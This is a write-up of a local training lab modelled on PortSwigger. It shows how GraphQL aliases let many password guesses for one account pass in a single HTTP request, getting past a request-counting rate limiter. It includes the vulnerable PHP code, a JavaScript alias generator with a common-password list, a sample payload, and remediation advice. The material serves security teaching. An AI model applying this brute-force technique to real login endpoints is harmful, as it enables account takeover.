# Bypassing GraphQL brute-force protection

## 1. Origin and objective

This local lab recreates the [PortSwigger GraphQL brute-force protection bypass lab](https://portswigger.net/web-security/graphql/lab-graphql-brute-force-protection-bypass).

The alias behavior referenced in this writeup is documented in the official [What is GraphQL? - Aliases](https://portswigger.net/web-security/graphql/what-is-graphql#aliases) documentation.

The objective is to use GraphQL aliases to test multiple passwords for `carlos` in a single HTTP request, bypassing a rate limiter that counts requests rather than authentication attempts.

In this local implementation, Carlos's correct password is `michael` so that the result can be reproduced consistently.

## 2. Build and start the lab

Open a terminal in the directory containing the topic's `docker-compose.yml` file:

```powershell
docker compose up --build -d
```

Open the lab at:

```text
http://localhost:8402
```

Stop the topic with:

```powershell
docker compose down
```

## 3. Root cause and vulnerable source-code analysis

The application limits the number of HTTP requests, but it does not limit how many times the `login` resolver can be executed inside one GraphQL document.

The main source file is [`app/graphql.php`](app/graphql.php). The request handling has two relevant paths:

1. A normal login request: the rate limiter is checked.
2. A request containing multiple aliases: each alias is processed in a loop without incrementing or checking `login_attempts` again.

### 3.1. The rate limiter only counts HTTP requests

For a normal login request, the application removes old timestamps and blocks the request after five requests within ten seconds:

```php
$now = time();
$_SESSION['login_attempts'] = array_values(array_filter(
    $_SESSION['login_attempts'] ?? [],
    static fn (int $timestamp): bool => $timestamp > $now - 10
));

if (count($_SESSION['login_attempts']) >= 5) {
    gql_json(errors: [['message' => 'Too many requests']]);
}

$_SESSION['login_attempts'][] = $now;
```

This code runs only when the parser does not find a multi-alias request. It therefore treats one HTTP request as one login attempt.

### 3.2. Aliases create multiple resolver calls

The parser identifies `login` mutations in the query:

```php
preg_match_all(
    '/(?:\b([A-Za-z_][A-Za-z0-9_]*)\s*:\s*)?login\s*.../i',
    $query,
    $matches,
    PREG_SET_ORDER
);
```

The application then loops over every match:

```php
$result = [];

foreach ($matches as $match) {
    $alias = $match[1] !== '' ? $match[1] : 'login';

    // Extract username and password from this alias.
    $ok = strtolower($username) === 'carlos'
        && $password === 'michael';

    $result[$alias] = [
        'token' => $ok ? bin2hex(random_bytes(12)) : null,
        'success' => $ok,
    ];
}
```

This loop performs multiple credential checks without invoking the rate limiter again. That is the logic flaw and the brute-force sink in this lab.

An alias changes the name of a field in the response, but it does not change which resolver is executed. As a result, multiple aliases invoke the same `login` resolver multiple times within one GraphQL document. The local parser accepts valid GraphQL alias names such as `attempt0`, `bruteforce0`, and `password23`.

### 3.3. Data flow

```mermaid
flowchart LR
    A["Candidate passwords"] --> B["GraphQL aliases"]
    B --> C["One HTTP POST /graphql/v1"]
    C --> D["Rate limiter counts one request"]
    C --> E["Many login resolver executions"]
    E --> F["One alias returns success true"]
    F --> G["Recover Carlos password"]
    G --> H["Normal login"]
    H --> I["Lab solved"]
```

## 4. Step-by-step reproduction

### Step 1 - Identify the normal login request

Open **My account**, enter an incorrect password for `carlos`, and intercept the request with Burp.

A shortened GraphQL request looks like this:

```json
{
  "query": "mutation login($input: LoginInput!) { login(input: $input) { token success } }",
  "operationName": "login",
  "variables": {
    "input": {
      "username": "carlos",
      "password": "wrong"
    }
  }
}
```

The purpose of this step is to identify the mutation name, input structure, and response fields accepted by the application.

![Baseline login request with an incorrect password and a false response](assets/step-01-baseline-login.png)

### Step 2 - Confirm the rate limit

Send several incorrect requests in Burp Repeater. After the threshold is exceeded, the server returns:

```json
{
  "errors": [
    {
      "message": "Too many requests"
    }
  ]
}
```

This result shows that the defense is applied at the HTTP-request level. That is a clue to investigate whether one GraphQL request can contain multiple login attempts.

The following image records the incorrect login request and the `Too many requests` response after the rate limit is exceeded:

![Too many requests response after exceeding the rate limit](assets/step-02-rate-limit.png)

### Step 3 - Understand GraphQL aliases

An alias changes the response key but does not change the resolver that is executed.

For example:

```graphql
mutation {
  attempt0: login(input: {username: "carlos", password: "wrong1"}) {
    token
    success
  }
  attempt1: login(input: {username: "carlos", password: "wrong2"}) {
    token
    success
  }
}
```

Only one HTTP request is sent, but GraphQL processes two independent `login` calls. The response contains two keys, `attempt0` and `attempt1`.

### Step 4 - Generate many aliases with a script

To test multiple passwords, we need to create a large GraphQL request containing many aliases. Writing dozens or hundreds of mutations manually is error-prone, so PortSwigger recommends using a script to generate the request.

The following script uses the password list from the PortSwigger authentication labs, creates one `bruteforceN` alias for each password, and copies the mutation to the clipboard:

````javascript
const passwords = `
123456,password,12345678,qwerty,123456789,12345,1234,111111,1234567,
dragon,123123,baseball,abc123,football,monkey,letmein,shadow,master,
666666,qwertyuiop,123321,mustang,1234567890,michael,654321,superman,
1qaz2wsx,7777777,121212,000000,qazwsx,123qwe,killer,trustno1,jordan,
jennifer,zxcvbnm,asdfgh,hunter,buster,soccer,harley,batman,andrew,
tigger,sunshine,iloveyou,2000,charlie,robert,thomas,hockey,ranger,
daniel,starwars,klaster,112233,george,computer,michelle,jessica,pepper,
1111,zxcvbn,555555,11111111,131313,freedom,777777,pass,maggie,159753,
aaaaaa,ginger,princess,joshua,cheese,amanda,summer,love,ashley,nicole,
chelsea,biteme,matthew,access,yankees,987654321,dallas,austin,thunder,
taylor,matrix,mobilemail,mom,monitor,monitoring,montana,moon,moscow
`.replace(/\s+/g, '').split(',');

const query = passwords
    .map((password, index) => `
bruteforce${index}: login(input: {
    password: "${password}",
    username: "carlos"
}) {
    token
    success
}
`.trim())
    .join('\n');

copy(query);
console.log('The query has been copied to your clipboard.');
````

Run the script as follows:

1. Open the lab in Burp Browser.
2. Right-click the page and select **Inspect**.
3. Select the **Console** tab.
4. Paste the script and press **Enter**.
5. Paste the generated mutation into Repeater and place it inside a valid GraphQL request.

The following image records the script running in the Burp Browser Console and the message confirming that the request was copied to the clipboard:

![Script generating GraphQL aliases in the Burp Browser Console](assets/step-04-alias-script.png)

The script only generates the GraphQL mutation; it does not send the request. The request is sent from Repeater so that the learner can inspect both the request and the response.

### Step 5 - Send the brute-force mutation

After Step 4, the script generates one alias for each password in the PortSwigger password list, for example:

```
bruteforce0:login(input:{password: "123456", username: "carlos"}) {
        token
        success
    }


bruteforce1:login(input:{password: "password", username: "carlos"}) {
        token
        success
    }


bruteforce2:login(input:{password: "12345678", username: "carlos"}) {
        token
        success
    }


bruteforce3:login(input:{password: "qwerty", username: "carlos"}) {
        token
        success
    }


bruteforce4:login(input:{password: "123456789", username: "carlos"}) {
        token
        success
    }
....

```

This payload is effective because each alias creates a separate credential attempt while the entire document remains inside one HTTP request. The `success` field is requested so that the successful alias can be identified easily.

In the generated request, alias `bruteforce23` corresponds to the password `michael`. Search the response for the object containing `"success": true` to identify the successful alias.

### Step 6 - Identify the successful alias

Send the mutation in Burp and search the response for:

```json
"success": true
```

The corresponding alias reveals the correct password. In this local implementation, the password is:

```text
michael
```

The following image directly demonstrates alias `bruteforce23` testing the password `michael` and receiving `"success": true` with a valid token:

![Alias bruteforce23 returning success true](assets/step-06-alias-success.png)

### Step 7 - Log in normally

Use the recovered credentials:

```text
carlos:michael
```

The application accepts the login and displays the **Lab solved** banner.

The following image confirms a successful login using the recovered credentials:

![Successful login with the Carlos account](assets/step-06-login-success.png)

## 5. Secure reference and remediation

Compare the vulnerable implementation with [`secure-reference/graphql.php`](secure-reference/graphql.php).

A secure rate limit must account for the number of credential attempts and the query cost, not only the number of HTTP requests:

```php
if ($operationContainsManyLoginFields || $queryCost > 20) {
    http_response_code(429);
    exit('Too many requests');
}
```

The following controls should be combined:

- Rate-limit by account or username, IP/origin, and the total number of credential attempts.
- Reject or strictly limit aliases on authentication mutations.
- Enforce GraphQL depth limits and a query-complexity budget.
- Use MFA, controlled account lockout, and monitoring.
- Do not treat one GraphQL document as a single login attempt.

## 6. Prevention checklist

- Count authentication-resolver executions, not only HTTP requests.
- Apply throttling by account, identity, and origin.
- Block alias-heavy authentication mutations.
- Enforce query-depth and query-complexity limits.
- Keep login error responses consistent to reduce account enumeration.
- Add MFA and alerting for repeated credential failures.
